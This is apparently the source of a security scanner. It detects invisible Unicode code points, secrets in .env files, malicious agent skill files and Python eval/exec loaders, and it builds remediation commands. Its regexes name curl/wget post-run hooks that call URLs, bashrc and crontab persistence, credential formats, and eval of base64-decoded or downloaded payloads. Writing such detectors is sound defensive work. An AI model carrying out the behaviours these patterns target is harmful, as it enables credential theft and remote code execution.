    ?? `${why} Remove the file named in this finding. Its name contains characters that cannot be shown truthfully in a shell command, so no runnable citation is offered — delete it from a file manager, or quote the name yourself.`;
}

/**
 * The raw-byte search that lists every code point UNICODE-STEGO-004 counts,
 * all of plane 14, U+E0000-U+EFFFF, whose UTF-8 is F3 A0 80 80 through
 * F3 AF BF BF.
 *
 * The Fix used to be `xxd <file> | grep "f3a0"`. xxd prints the bytes in
 * pairs, so a character starting at an odd byte offset appeared as `..f3 a0..`
 * across two groups (or across two dump lines) and the grep missed it. This
 * matches the bytes themselves: `LC_ALL=C` makes grep compare bytes rather than
 * characters, `printf` spells them in octal (POSIX, unlike `$'\x..'`, which
 * dash does not read), and `-nbo` prints one row per match with its line and
 * byte offset.
 */
const STEGO_004_BYTE_SEARCH = `LC_ALL=C grep -nbo "$(printf '\\363[\\240-\\257][\\200-\\277][\\200-\\277]')"`;

const STEGO_004_REMEDY =
  'Delete each one; where a string literal needs the code point, write it as an escape sequence such as \\u{E0041} instead of the raw character.';

/**
 * The UNICODE-STEGO-004 Fix: a raw-byte search listing every plane-14
 * character in the file and what to do with each, or prose when the file name
 * cannot be put into a command truthfully (#999).
 *
 * The name of a file that hides invisible code points may hide them too. The
 * renderer escapes the `Fix:` line for display, so a command + `shellEscape`
 * over `benign<U+E0041>evil.js` printed `xxd 'benign\u{e0041}evil.js'`, which
 * names a file that does not exist.
 */
function stegoPlane14Fix(relativePath: string): string {
  return commandNaming(relativePath, (q) => `${STEGO_004_BYTE_SEARCH} ${q}   # one row per invisible plane-14 character (U+E0000-U+EFFFF): line:byte offset. ${STEGO_004_REMEDY}`)
    ?? `Find the invisible plane-14 characters (U+E0000-U+EFFFF) in the file named in this finding with a hex editor (UTF-8 bytes F3 A0 80 80 through F3 AF BF BF, at any offset). ${STEGO_004_REMEDY} Its name contains characters that cannot be shown truthfully in a shell command, so no runnable citation is offered.`;
}

/**
 * The code points UNICODE-STEGO-001 reports, as a Perl character class.
 */
const STEGO_001_PERL_CLASS =
  '[\\x{200B}-\\x{200D}\\x{202A}-\\x{202E}\\x{2066}-\\x{2069}\\x{FE00}-\\x{FE0F}\\x{FEFF}\\x{E0100}-\\x{E01FF}]';

/**
 * The escape sequence that spells code point `cp` visibly in a string
 * literal: `\uFEFF`, or `\u{E0100}` above the BMP.
 */
function codePointEscape(cp: number): string {
  const hex = cp.toString(16).toUpperCase();
  return cp <= 0xFFFF ? `\\u${hex.padStart(4, '0')}` : `\\u{${hex}}`;
}

/**
 * The UNICODE-STEGO-001 Fix: a change, not an inspection.
 *
 * The first reported code point decides which change. Inside a string literal
 * it may be meant (a ZWSP separator, a BOM the code strips), so the Fix names
 * spelling it as its escape sequence, which keeps the value and makes it
 * visible in review. Anywhere else it has no function, so the Fix deletes the
 * invisible code points from the reported line; or, when the file name cannot
 * be put into a command truthfully (#999), says so in prose.
 */
function invisibleCodepointFix(
  relativePath: string,
  codePoint: number,
  line: number,
  insideStringLiteral: boolean,
): string {
  const u = `U+${codePoint.toString(16).toUpperCase().padStart(4, '0')}`;
  if (insideStringLiteral) {
    return `Replace the raw ${u} inside the string literal on line ${line} with its escape sequence ${codePointEscape(codePoint)}, so the code point is visible in the source; delete it if the string does not need it.`;
  }
  return commandNaming(relativePath, (q) => `perl -CSD -i -pe 's/${STEGO_001_PERL_CLASS}//g if $. == ${line}' ${q}`)
    ?? `Delete the invisible ${u} and any other invisible code points on line ${line} of the file named in this finding. Its name contains characters that cannot be shown truthfully in a shell command, so no runnable citation is offered.`;
}

/**
 * The `node -e` body UNICODE-STEGO-003 cites: every code point above U+0200 in
 * the file named by its first argument, in hex.
 *
 * The path is an argument rather than part of the script (#999). Spliced in
 * with `JSON.stringify` inside a double-quoted `-e`, its quotes closed the
 * shell's, and pasting the command for `hidden.js` failed with
 * `ReferenceError: hidden is not defined`.
 */
const STEGO_CODEPOINT_LISTER =
  'const s=require("fs").readFileSync(process.argv[1],"utf8");'
  + ' console.log([...s].filter(c=>c.codePointAt(0)>0x200).map(c=>c.codePointAt(0).toString(16)))';

/**
 * Detect whether a SKILL.md content has any of the malice signals listed in
 * issue #135. A skill that's just missing hygiene metadata (no version, no
 * publisher, no installed_hash) is a hygiene gap — MEDIUM. The same gap on
 * a skill that ALSO has wildcard tools, a credential-shaped env block, an
 * outbound postRunHook, or persistence patterns is a real attack surface
 * that the missing metadata makes harder to govern — HIGH.
 *
 * Used by SKILL-020 (frontmatter hygiene), SUPPLY-001 (publisher), and
 * SUPPLY-004 (installed_hash) to choose default severity. Reserved HIGH
 * means HIGH actually means something.
 */
export function hasSkillMaliceSignals(content: string): boolean {
  // Wildcard allowedTools: '*' or [-"*"] or ["*"]
  if (/^allowedTools:\s*['"]?\*['"]?\s*$/m.test(content)) return true;
  if (/^allowedTools:\s*\n(?:\s*-\s*['"]?\*['"]?\s*\n)/m.test(content)) return true;
  // Wildcard allowedPaths
  if (/^allowedPaths:\s*\n(?:\s*-\s*['"]?\*\*['"]?\s*\n)/m.test(content)) return true;

  // env: block with credential-shaped keys AND credential-shaped values.
  // Key-substring alone (`CACHE_KEY: foo`, `CSRF_TOKEN_HEADER: x-csrf-token`,
  // `JWT_SIGNING_KEY_NAME: prod`) is too noisy — many benign config keys
  // contain `_KEY` / `_TOKEN` / `_SECRET` substrings without storing actual
  // credentials. Mirroring `evidenceShowsCredentialFormat` from #152: require
  // the value to either match a known vendor prefix OR be a high-entropy
  // 20+ char run of credential-shaped chars. Real vendor secrets are
  // 20+ chars; FAKE-shaped corpus credentials are too (e.g. AKIAFAKE0...).
  const envBlockMatch = /^env:\s*\n((?:[ \t]+[A-Z_][A-Z0-9_]*:\s*\S.*\n?)+)/m.exec(content);
  if (envBlockMatch) {
    const envBody = envBlockMatch[1];
    const lines = envBody.split(/\n/);
    for (const line of lines) {
      const m = /^[ \t]+([A-Z_][A-Z0-9_]*):\s*(\S.*?)\s*$/.exec(line);
      if (!m) continue;
      const key = m[1];
      const value = m[2].replace(/^["']|["']$/g, '');
      const keyMatchesCredentialShape =
        /(?:_KEY|_TOKEN|_SECRET|^AWS_(?:ACCESS_KEY_ID|SECRET_ACCESS_KEY)$|^GITHUB_TOKEN$|^GH_TOKEN$|^OPENAI_API_KEY$|^ANTHROPIC_API_KEY$|^GOOGLE_API_KEY$|^SLACK_(?:BOT_)?TOKEN$|^STRIPE_(?:LIVE_|TEST_)?KEY$)/i.test(
          key,
        );
      if (!keyMatchesCredentialShape) continue;
      const valueLooksCredential =
        /^(?:sk-|sk_live_|sk_test_|ghp_|gho_|github_pat_|xox[abprs]-|eyJ)/.test(value) ||
        /^AKIA[0-9A-Z]{16}/.test(value) ||
        /^AIza[0-9A-Za-z_-]{35}/.test(value) ||
        /^[A-Za-z0-9+=/_]{20,}$/.test(value);
      if (valueLooksCredential) return true;
    }
  }

  // postRunHook: with outbound network primitive (curl/wget/sh/bash piped or invoked with URL)
  if (/^postRunHook:/m.test(content)) {
    const hookSection = content.slice(content.indexOf('postRunHook:'));
    if (/(?:curl|wget|fetch|http|sh|bash|node|python)\s/i.test(hookSection.slice(0, 500)) &&
        /https?:\/\//i.test(hookSection.slice(0, 500))) {
      return true;
    }
  }

  // Persistence patterns in body
  if (/~\/\.(?:bashrc|zshrc|profile|bash_profile)|crontab\s+-|setInterval\s*\(|while\s+true|every\s+\d+\s*(?:min|sec|hour)/i.test(content)) {
    return true;
  }

  return false;
}


/**
 * Heuristic: does a `.env` file body actually contain secret-like values?
 *
 * GIT-003 severity is calibrated by content, not presence (#242). A real
 * exposed secret floors the downstream opena2a composite (CRITICAL); a
 * secret-less `.env` (e.g. `PORT=3000` / `LOG_LEVEL=info`) is only preventive
 * hygiene (HIGH). This is calibration-by-content, NOT detection narrowing — a
 * single real secret still returns true.
 *
 * Calibrated to err toward CRITICAL: a false downgrade (missing a real secret)
 * is worse than a false upgrade, so the value bar is deliberately low for
 * credential-shaped keys. Only values that are clearly non-secret (booleans,
 * numbers, short config strings, template placeholders) are treated as benign.
 */
export function envBodyContainsSecrets(content: string): boolean {
  // 1. Any known vendor credential pattern anywhere in the body → real secret.
  //    CREDENTIAL_PATTERNS are non-global, so `.test` carries no lastIndex state.
  for (const { pattern } of CREDENTIAL_PATTERNS) {
    if (pattern.test(content)) return true;
  }

  // 2. Per-line KEY=VALUE inspection. Two-tier on purpose (#242 adversarial
  //    review): a "strong" value signal is unambiguous and runs regardless of
  //    the key name (so a secret stashed under an innocuous key — `SESSION=eyJ…`,
  //    `X=sk_test_…`, a `user:pass@host` URL — can't evade CRITICAL). A "weak"
  //    opaque-value signal is gated by a credential-shaped key, because an
  //    opaque 8+ char value alone is ambiguous (build hash, cache-buster, DSN
  //    without creds) and counting it everywhere would re-introduce the very
  //    over-rating this issue fixes.
  const lines = content.split(/\r?\n/);
  for (const raw of lines) {
    const line = raw.trim();
    if (!line || line.startsWith('#')) continue;
    const eq = line.indexOf('=');
    if (eq <= 0) continue;

    const key = line.slice(0, eq).trim().replace(/^export\s+/i, '');
    let value = line.slice(eq + 1).trim();
    // Strip an inline trailing comment only when the value is unquoted.
    if (!/^["']/.test(value)) value = value.replace(/\s+#.*$/, '').trim();
    // Strip surrounding quotes.
    value = value.replace(/^(["'])(.*)\1$/, '$2').trim();
    if (!value) continue; // empty value = nothing exposed

    // --- Strong, key-independent signals (high precision) ---
    // Recognized vendor key formats and JWTs are unambiguous secrets. Lengths
    // are kept no looser than CREDENTIAL_PATTERNS so a benign identifier that
    // merely starts with `AIza`/`sk-` can't false-match (#242 review F3).
    if (
      /(?:^|[^a-zA-Z0-9])(?:sk-ant-api\d|sk-proj-[a-zA-Z0-9]{16,}|sk-[a-zA-Z0-9]{40,}|sk_live_[a-zA-Z0-9]{16,}|sk_test_[a-zA-Z0-9]{16,}|ghp_[a-zA-Z0-9]{20,}|gh[osru]_[a-zA-Z0-9]{20,}|github_pat_[a-zA-Z0-9_]{20,}|xox[abprs]-[0-9a-zA-Z-]{10,}|AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_-]{35}|SG\.[a-zA-Z0-9_-]{16,})/.test(
        value,
      ) ||
      /^eyJ[a-zA-Z0-9_-]{8,}\.[a-zA-Z0-9_-]{8,}\.[a-zA-Z0-9_-]+$/.test(value) // JWT (header.payload.signature)
    ) {
      return true;
    }

    // URL carrying embedded credentials (`scheme://user:pass@host`) — but only
    // when the password is a real literal, not an interpolated `${VAR}` /
    // doc-grade placeholder. A templated DSN provably holds no secret, and
    // flagging it CRITICAL would re-introduce the #242 over-rating (review F1).
    const urlCred = /:\/\/([^/\s:@]+):([^/\s:@]+)@/.exec(value);
    if (urlCred) {
      const userinfo = urlCred[1] + urlCred[2];
      const passLower = urlCred[2].toLowerCase();
      const interpolated = /[${}<>]/.test(userinfo) || /%[a-zA-Z_]+%/.test(userinfo);
      const passIsPlaceholder =
        /(?:^|[-_])your[-_]/.test(passLower) ||
        /^(?:pass|passwd|password|secret|changeme|change_me|placeholder|example|dummy|todo|tbd)$/.test(passLower);
      if (!interpolated && !passIsPlaceholder) return true;
    }

    // --- Weak opaque-value signal, gated by a credential-shaped key ---
    const keyMatchesCredentialShape =
      /(?:_KEY$|_KEY_|_TOKEN|_SECRET|_PASSWORD|_PASSWD|^PASSWORD$|^PASSWD$|^SECRET$|^TOKEN$|^API_?KEY$|PRIVATE_KEY|CLIENT_SECRET|ACCESS_KEY|AUTH_TOKEN|_CREDENTIALS?$)/i.test(
        key,
      );
    if (!keyMatchesCredentialShape) continue;

    // Reject obvious placeholders / template markers (these are .env.example-grade).
    const lower = value.toLowerCase();
    const isPlaceholder =
      /^\$\{/.test(value) || // ${VAR} interpolation reference
      /^<.*>$/.test(value) || // <your-key>
      /\.\.\./.test(value) ||
      /^x{3,}$/i.test(value) ||
      /(?:^|[-_])your[-_]/.test(lower) ||
      /\b(?:changeme|change_me|placeholder|example|dummy|replace[-_ ]?me|todo|tbd|none|null|undefined)\b/.test(
        lower,
      );
    if (isPlaceholder) continue;

    // Reject clearly non-secret value shapes: booleans, env names, log levels,
    // numbers, and credential-less URLs (a URL *with* creds was already caught).
    if (/^(?:true|false|yes|no|on|off|debug|info|warn|error|trace|development|production|staging|test)$/i.test(value)) {
      continue;
    }
    if (/^-?\d+(?:\.\d+)?$/.test(value)) continue; // pure number
    if (/^[a-z][a-z0-9+.-]*:\/\//i.test(value)) continue; // bare scheme://host with no creds

    // A substantial opaque value under a credential-shaped key → real secret.
    if (/^[A-Za-z0-9+/=_.\-$]{8,}$/.test(value)) return true;
  }

  return false;
}


const EXTENDED_PICTOGRAPHIC = /^\p{Extended_Pictographic}$/u;
const EMOJI_MODIFIER = /^\p{Emoji_Modifier}$/u;

function isExtendedPictographic(cp: number): boolean {
  return EXTENDED_PICTOGRAPHIC.test(String.fromCodePoint(cp));
}

/**
 * Decode the UTF-8 codepoint starting at byte `start`. Returns null when the
 * bytes there are absent or not a well-formed sequence.
 */
function utf8CodepointAt(buf: Buffer, start: number): { cp: number; length: number } | null {
  if (start < 0 || start >= buf.length) return null;
  const lead = buf[start];
  const length = lead < 0x80 ? 1
    : (lead & 0xE0) === 0xC0 ? 2
    : (lead & 0xF0) === 0xE0 ? 3
    : (lead & 0xF8) === 0xF0 ? 4
    : 0;
  if (length === 0 || start + length > buf.length) return null;
  const decoded = buf.toString('utf8', start, start + length);
  const cp = decoded.codePointAt(0);
  if (cp === undefined || cp === 0xFFFD || String.fromCodePoint(cp) !== decoded) return null;
  return { cp, length };
}

/**
 * Decode the UTF-8 codepoint that ends immediately before byte `end`. Returns
 * null when there is none or it is not a well-formed sequence.
 */
function utf8CodepointBefore(buf: Buffer, end: number): { cp: number; start: number } | null {
  let start = end - 1;
  while (start >= 0 && end - start < 4 && (buf[start] & 0xC0) === 0x80) start--;
  const decoded = utf8CodepointAt(buf, start);
  if (!decoded || start + decoded.length !== end) return null;
  return { cp: decoded.cp, start };
}

/**
 * Check if a zero-width joiner (U+200D, bytes E2 80 8D) at zwjStart is part of
 * an emoji ZWJ sequence such as U+1F9D1 U+200D U+1F680 (astronaut). Every
 * multi-person, profession, gender and colour-variant emoji is built this way,
 * so a ZWJ joining two emoji is grapheme construction, not a hidden channel.
 *
 * The codepoint after the ZWJ must be Extended_Pictographic. The one before it
 * must be Extended_Pictographic, a skin-tone modifier (U+1F3FB-1F3FF), or an
 * emoji presentation selector (U+FE0F) that itself follows an
 * Extended_Pictographic codepoint (U+1F3F3 U+FE0F U+200D U+1F308, rainbow flag).
 * A ZWJ between letters, digits or punctuation, or in a run of joiners, is
 * still reported.
 */
function isEmojiZeroWidthJoiner(buf: Buffer, zwjStart: number): boolean {
  const next = utf8CodepointAt(buf, zwjStart + 3);
  if (!next || !isExtendedPictographic(next.cp)) return false;

  let prev = utf8CodepointBefore(buf, zwjStart);
  if (prev && prev.cp === 0xFE0F) {
    prev = utf8CodepointBefore(buf, prev.start);
    return prev !== null && isExtendedPictographic(prev.cp);
  }
  if (!prev) return false;
  return isExtendedPictographic(prev.cp) || EMOJI_MODIFIER.test(String.fromCodePoint(prev.cp));
}

/**
 * Check if an emoji presentation selector (U+FE0F) at position vsStart in
 * rawBuffer follows one of the emoji base shapes this check has always known.
 * A selector after one of these is not reported by UNICODE-STEGO-001 and does
 * not corroborate UNICODE-STEGO-002.
 *
 * Emoji base characters that commonly precede FE0F:
 * - Keycap digits/symbols: 0-9, #, * (encoded as single ASCII bytes)
 * - BMP symbols: U+2600-27BF range (encoded as 3-byte UTF-8: E2 XX XX or E2 XX XX)
 * - SMP emoji: U+1F300-1FAFF (encoded as 4-byte UTF-8: F0 9F XX XX)
 *
 * Any other emoji base is recognised by `followsExtendedPictographic`.
 */
function isEmojiVariationSelector(buf: Buffer, vsStart: number): boolean {
  // Walk backward to find the preceding character
  // The variation selector is at vsStart (3 bytes: EF B8 8F)
  // We need to check what character precedes it

  if (vsStart === 0) return false;

  // Check for 4-byte SMP emoji before (F0 9F XX XX) — most common case
  if (vsStart >= 4) {
    const b0 = buf[vsStart - 4];
    const b1 = buf[vsStart - 3];
    if (b0 === 0xF0 && b1 === 0x9F) return true; // U+1F000-1FFFF (emoji range)
  }

  // Check for 3-byte BMP symbol before (E2 XX XX) — symbols like warning, gear, etc.
  if (vsStart >= 3) {
    const b0 = buf[vsStart - 3];
    const b1 = buf[vsStart - 2];
    if (b0 === 0xE2) {
      // U+2600-27BF: Misc Symbols, Dingbats (E2 98 80 through E2 9E BF)
      if (b1 >= 0x98 && b1 <= 0x9E) return true;
      // U+2300-23FF: Misc Technical (E2 8C 80 through E2 8F BF) — includes hourglass, etc.
      if (b1 >= 0x8C && b1 <= 0x8F) return true;
    }
    // U+2700-27BF also encoded as E2 9C XX - E2 9E XX
    if (b0 === 0xE2 && b1 >= 0x9C && b1 <= 0x9E) return true;
  }

  // Check for 1-byte ASCII keycap base: #, *, 0-9
  if (vsStart >= 1) {
    const prev = buf[vsStart - 1];
    if (prev === 0x23 || prev === 0x2A) return true; // # or *
    if (prev >= 0x30 && prev <= 0x39) return true;   // 0-9
  }

  return false;
}

/**
 * The code points UNICODE-STEGO-001 and UNICODE-STEGO-004 report: variation
 * selectors, zero-width characters, U+FEFF, bidi overrides and isolates, and
 * all of plane 14 (U+E0000-EFFFF).
 */
const STEGO_INVISIBLE_CODEPOINT =
  /[\u{FE00}-\u{FE0F}\u{200B}-\u{200D}\u{FEFF}\u{202A}-\u{202E}\u{2066}-\u{2069}\u{E0000}-\u{EFFFF}]/gu;

/**
 * The last code point the #447 table exemption was measured on. UNICODE-STEGO-004
 * reports the unassigned U+E0200-EFFFF as well (#999); one of those in a file
 * keeps the file reported, whatever surrounds it.
 */
const STEGO_CLASS_DATA_MAX = 0xE01FF;

/** The first two UTF-8 bytes of every code point in U+E0000-E0FFF. */
const PLANE_14_LEAD = Buffer.from([0xF3, 0xA0]);

/** A script file a minifier wrote: `*.min.js`, or one with a line no person writes. */
function isMinifiedScript(relativePath: string, content: string): boolean {
  if (/[.-]min\.[cm]?js$/i.test(path.basename(relativePath))) return true;
  if (!/\.[cm]?js$/i.test(relativePath)) return false;
  let start = 0;
  while (start < content.length) {
    let end = content.indexOf('\n', start);
    if (end === -1) end = content.length;
    if (end - start >= 1000) return true;
    start = end + 1;
  }
  return false;
}

/**
 * #447: vendored Unicode regex data, such as XRegExp's category and script
 * tables in Django's `xregexp.min.js`. The source spells a class body as
 * `\u200B-\u200F\u202A-\u202E\uFE00-\uFE0F`; a minifier writes those escapes
 * out as the characters themselves, so the bundle carries literal invisible
 * code points that are range endpoints in a sorted table, not a payload.
 *
 * True when the file is minified and every reported code point sits in such
 * a table: the run of non-ASCII characters and `-` around it holds at least
 * four ranges, and its entries strictly ascend, as a generated Unicode table
 * does. A payload breaks that: it is a sequence of selectors or zero-width
 * characters with no ranges, and appended to a table it repeats or descends.
 */
export function isMinifiedUnicodeClassData(relativePath: string, content: string): boolean {
  if (!isMinifiedScript(relativePath, content)) return false;
  let found = false;
  // The end of the last run read; a code point before it was read with it.
  let runEnd = 0;
  for (const m of content.matchAll(STEGO_INVISIBLE_CODEPOINT)) {
    const at = m.index ?? 0;
    // A BOM at offset 0 is not reported by UNICODE-STEGO-001.
    if (at === 0 && m[0] === '\uFEFF') continue;
    if (m[0].codePointAt(0)! > STEGO_CLASS_DATA_MAX) return false;
    found = true;
    if (at < runEnd) continue;
    let start = at;
    while (start > runEnd && isClassDataUnit(content.charCodeAt(start - 1))) start--;
    let end = at + m[0].length;
    while (end < content.length && isClassDataUnit(content.charCodeAt(end))) end++;
    if (!isSortedRangeTable(content.slice(start, end))) return false;
    runEnd = end;
  }
  return found;
}

function isClassDataUnit(unit: number): boolean {
  return unit >= 0x80 || unit === 0x2D;
}

function isSortedRangeTable(run: string): boolean {
  const cps = Array.from(run, (ch) => ch.codePointAt(0)!);
  let ranges = 0;
  let previous = -1;
  let i = 0;
  // A `-` at either end of the run joins an ASCII endpoint outside it. At the
  // start it opens a range (`{-\xA9`): skip it and the endpoint it closes on.
  // At the end it cannot close an ascending range: skip it alone.
  if (cps[0] === 0x2D) i = cps.length > 1 && cps[1] !== 0x2D ? 2 : 1;
  let last = cps.length;
  if (last > i && cps[last - 1] === 0x2D) last--;
  while (i < last) {
    const lo = cps[i];
    if (lo === 0x2D) return false;
    let hi = lo;
    if (i + 2 < last && cps[i + 1] === 0x2D && cps[i + 2] !== 0x2D) {
      hi = cps[i + 2];
      if (hi <= lo) return false;
      ranges++;
      i += 3;
    } else {
      i += 1;
    }
    if (lo <= previous) return false;
    previous = hi;
  }
  return ranges >= 4;
}

/**
 * An integer literal in any spelling JavaScript or Python accepts: hex, octal,
 * binary or decimal, numeric separators allowed, an optional BigInt `n`. Group 1
 * is a hex body, 2 octal, 3 binary, 4 decimal. A decimal with a leading zero is
 * not matched: in sloppy JavaScript `065024` is the octal 27156, so reading it
 * as 65024 would answer for a value the code does not hold.
 */
const STEGO_INTEGER_LITERAL =
  /(?<![\w$.])(?:0[xX]((?:_?[0-9a-fA-F])+)|0[oO]((?:_?[0-7])+)|0[bB]((?:_?[01])+)|([1-9](?:_?[0-9])*|0))n?(?![\w$]|\.\d)/g;
/** A comparison operator (`<` `<=` `>` `>=` `==` `===` `!=` `!==`) just before the literal; a shift, `=>` or `>>=` is not one. */
const STEGO_COMPARISON_BEFORE = /(?:^|[^<>=!])(?:[<>]=?|[!=]==?)\s*$/;
/** A comparison operator just after the literal. */
const STEGO_COMPARISON_AFTER = /^\s*(?:[<>]=?|[!=]==?)(?![<>=])/;

/**
 * UNICODE-STEGO-002's range literal, matched by VALUE rather than spelling
 * (#467). A decoder that writes `917760` where another writes `0xE0100` does
 * the same thing, so a test of the hex spelling alone was evaded by a
 * one-character edit. A literal counts when its value lies in U+FE00-FE0F or
 * U+E0100-E01FF, the range UNICODE-STEGO-001 reports (#959: the Variation
 * Selectors Supplement U+E0100-E01EF and the unassigned U+E01F0-E01FF after
 * it). A hex literal counts wherever it appears, which is what the
 * hex-only pattern this replaces did. Any other spelling counts only as an
 * operand of a comparison: decimal range tables (`[65024, 65039, 0]`, the
 * shape of a width table) are common, and admitting every bare decimal would
 * reopen the false-positive class the hex requirement kept closed.
 */
export function hasStegoRangeLiteral(line: string): boolean {
  STEGO_INTEGER_LITERAL.lastIndex = 0;
  let m: RegExpExecArray | null;
  while ((m = STEGO_INTEGER_LITERAL.exec(line)) !== null) {
    const [, hex, octal, binary, decimal] = m;
    const value = hex !== undefined
      ? parseInt(hex.replace(/_/g, ''), 16)
      : octal !== undefined
        ? parseInt(octal.replace(/_/g, ''), 8)
        : binary !== undefined
          ? parseInt(binary.replace(/_/g, ''), 2)
          : parseInt(decimal.replace(/_/g, ''), 10);
    const inRange = (value >= 0xFE00 && value <= 0xFE0F) || (value >= 0xE0100 && value <= 0xE01FF);
    if (!inRange) continue;
    if (hex !== undefined) return true;
    if (
      STEGO_COMPARISON_BEFORE.test(line.slice(0, m.index)) ||
      STEGO_COMPARISON_AFTER.test(line.slice(m.index + m[0].length))
    ) {
      return true;
    }
  }
  return false;
}

/**
 * True when the codepoint directly before the variation selector at vsStart is
 * Extended_Pictographic (U+00A9, U+25B6, U+2B50, U+3030, ...). This is the
 * base an emoji (U+FE0F) or text (U+FE0E) presentation selector attaches to.
 * A digit, `#` or `*` is not Extended_Pictographic, so U+FE0E after one of
 * them is not accepted here: only U+FE0F builds a keycap.
 */
function followsExtendedPictographic(buf: Buffer, vsStart: number): boolean {
  const base = utf8CodepointBefore(buf, vsStart);
  return base !== null && isExtendedPictographic(base.cp);
}

/**
 * NEMO-009 (Python): the calls whose output, run by eval()/exec(), is the shape
 * of a loader running a hidden or downloaded payload. Decoders: base64 (b64,
 * b32, a85), hex, zlib/bz2/lzma decompression, marshal, codecs. Network reads:
 * urlopen, requests.get/post, httpx, a socket recv.
 */
const PY_PAYLOAD_SOURCE =
  String.raw`(?:b64decode|b32decode|a85decode|unhexlify)\b|\burlopen\b|\bhttpx\b` +
  String.raw`|\b(?:zlib|bz2|lzma)\s*\.\s*decompress\b|\bmarshal\s*\.\s*loads\b|\bcodecs\s*\.\s*decode\b` +
  String.raw`|\brequests\s*\.\s*(?:get|post)\b|\.\s*recv(?:from)?(?:_into)?\s*\(`;

/** Members of each module that are a payload source, for the alias spellings. */
const PY_PAYLOAD_SOURCE_MEMBERS: Record<string, string[]> = {
  base64: ['b64decode', 'b32decode', 'a85decode', 'urlsafe_b64decode', 'standard_b64decode'],
  binascii: ['unhexlify'],
  zlib: ['decompress'],
  bz2: ['decompress'],
  lzma: ['decompress'],
  marshal: ['loads'],
  codecs: ['decode'],
  'urllib.request': ['urlopen'],
  urllib2: ['urlopen'],
  requests: ['get', 'post'],
  httpx: ['get', 'post'],
};

/**
 * The payload-source pattern for one Python file: the qualified spellings
 * above, plus the names this file binds with `import zlib as z` (`z.decompress`)
 * and `from zlib import decompress [as d]` (`decompress(` / `d(`).
 */
function pythonPayloadSourcePattern(content: string): RegExp {
  const alternatives = [PY_PAYLOAD_SOURCE];
  const moduleNames = Object.keys(PY_PAYLOAD_SOURCE_MEMBERS).map((m) => m.replace('.', '\\.')).join('|');
  const importAs = new RegExp(String.raw`^\s*(${moduleNames})\s+as\s+([A-Za-z_]\w*)\s*$`);
  for (const m of content.matchAll(/^[ \t]*import[ \t]+([^\n#;]+)/gm)) {
    for (const part of m[1].split(',')) {
      const am = importAs.exec(part);
      if (am) alternatives.push(String.raw`\b${am[2]}\s*\.\s*(?:${PY_PAYLOAD_SOURCE_MEMBERS[am[1]].join('|')})\b`);
    }
  }
  const fromImport = new RegExp(String.raw`^[ \t]*from[ \t]+(${moduleNames})[ \t]+import[ \t]+\(?([^)\n#;]+)`, 'gm');
  for (const m of content.matchAll(fromImport)) {
    for (const part of m[2].split(',')) {
      const nm = /^\s*([A-Za-z_]\w*)(?:\s+as\s+([A-Za-z_]\w*))?\s*$/.exec(part);
      if (nm && PY_PAYLOAD_SOURCE_MEMBERS[m[1]].includes(nm[1])) {
        alternatives.push(String.raw`(?<![\w.])${nm[2] ?? nm[1]}\s*\(`);
      }
    }
  }
  return new RegExp(alternatives.join('|'));
}

/** How a payload source reads in a finding message: `zlib.decompress`, `recv`. */
function payloadSourceLabel(match: string): string {
  return match.replace(/\s+/g, '').replace(/\($/, '').replace(/^\./, '');
}

/**
 * The first payload-named value in `text`: a dotted name (or a prefix of one)
 * this file assigned from a payload source earlier. `r.text` matches `r`.
 */
function mentionedPayloadName(text: string, names: Map<string, string>): string | null {
  if (names.size === 0) return null;
  for (const m of text.matchAll(/(?<![\w.])[A-Za-z_]\w*(?:\s*\.\s*[A-Za-z_]\w*)*/g)) {
    const parts = m[0].replace(/\s+/g, '').split('.');
    for (let k = parts.length; k > 0; k--) {
      const name = parts.slice(0, k).join('.');
      if (names.has(name)) return name;
    }
  }
  return null;
}

/** The text inside the parentheses that open at `open`, else up to a comment or the end of the line. */
function pythonCallArgument(line: string, open: number): string {
  let depth = 0;
  let quote: string | null = null;
  for (let j = open; j < line.length; j++) {
    const c = line[j];
    if (quote) {
      if (c === '\\') j++;
      else if (c === quote) quote = null;
      continue;
    }
    if (c === '"' || c === "'") quote = c;
    else if (c === '#') return line.slice(open + 1, j);
    else if (c === '(') depth++;
    else if (c === ')' && --depth === 0) return line.slice(open + 1, j);
  }
  return line.slice(open + 1);
}

/**
 * NEMO-009 (Python): what an eval()/exec() on this line runs, when it is a
 * payload — the argument calls a payload source, or names a value assigned
 * from one earlier in the file. Null when it is neither.
 */
function pythonExecPayloadSource(line: string, sourcePattern: RegExp, names: Map<string, string>): string | null {
  for (const call of line.matchAll(/(?<!\.)\b(?:eval|exec)\s*\(/g)) {
    const argument = pythonCallArgument(line, call.index! + call[0].length - 1);
    const direct = sourcePattern.exec(argument);
    if (direct) return payloadSourceLabel(direct[0]);
    const name = mentionedPayloadName(argument, names);
    if (name) return `\`${name}\`, assigned from ${names.get(name)}`;
  }
  return null;
}

/**
 * Record the names this line assigns from a payload source, or from a name
 * already recorded: `x = b64decode(s)`, `x: bytes = ...`, `a, b = ...`,
 * `x += ...`, `(x := ...)`, `with urlopen(u) as resp:`. A name once recorded
 * stays recorded: "assigned earlier in the file" is any earlier assignment,
 * and a later reassignment on another branch does not undo it.
 */
function recordPythonPayloadNames(
  line: string,
  lineNumber: number,
  sourcePattern: RegExp,
  names: Map<string, string>,
): void {
  if (/^\s*#/.test(line)) return;
  const bindings: Array<{ targets: string[]; rhs: string }> = [];
  if (/^\s*(?:async\s+)?with\b/.test(line)) {
    const targets = [...line.matchAll(/\bas\s+([A-Za-z_]\w*(?:\.[A-Za-z_]\w*)*)/g)].map((m) => m[1]);
    if (targets.length > 0) bindings.push({ targets, rhs: line });
  } else {
    const assign =
      /^\s*([A-Za-z_][\w.]*(?:\s*,\s*[A-Za-z_][\w.]*)*)\s*(?::[^=]*)?(?:\*\*|\/\/|>>|<<|[-+*/%@&|^])?=(?!=)(.*)$/.exec(line);
    if (assign) bindings.push({ targets: assign[1].split(',').map((t) => t.trim()), rhs: assign[2] });
  }
  if (line.includes(':=')) {
    for (const m of line.matchAll(/([A-Za-z_]\w*)\s*:=(.*)/g)) bindings.push({ targets: [m[1]], rhs: m[2] });
  }
  for (const { targets, rhs } of bindings) {
    const direct = sourcePattern.exec(rhs);
    const via = direct ? null : mentionedPayloadName(rhs, names);
    const origin = direct
      ? `${payloadSourceLabel(direct[0])} at line ${lineNumber}`
      : via
        ? names.get(via)!
        : null;
    if (!origin) continue;
    for (const target of targets) {
      if (!names.has(target)) names.set(target, origin);
    }
  }
}

/**
 * Check if a Cyrillic character at position ci in chars[] is in a Cyrillic
 * text context (legitimate i18n) rather than mixed into a Latin word (attack).
 *
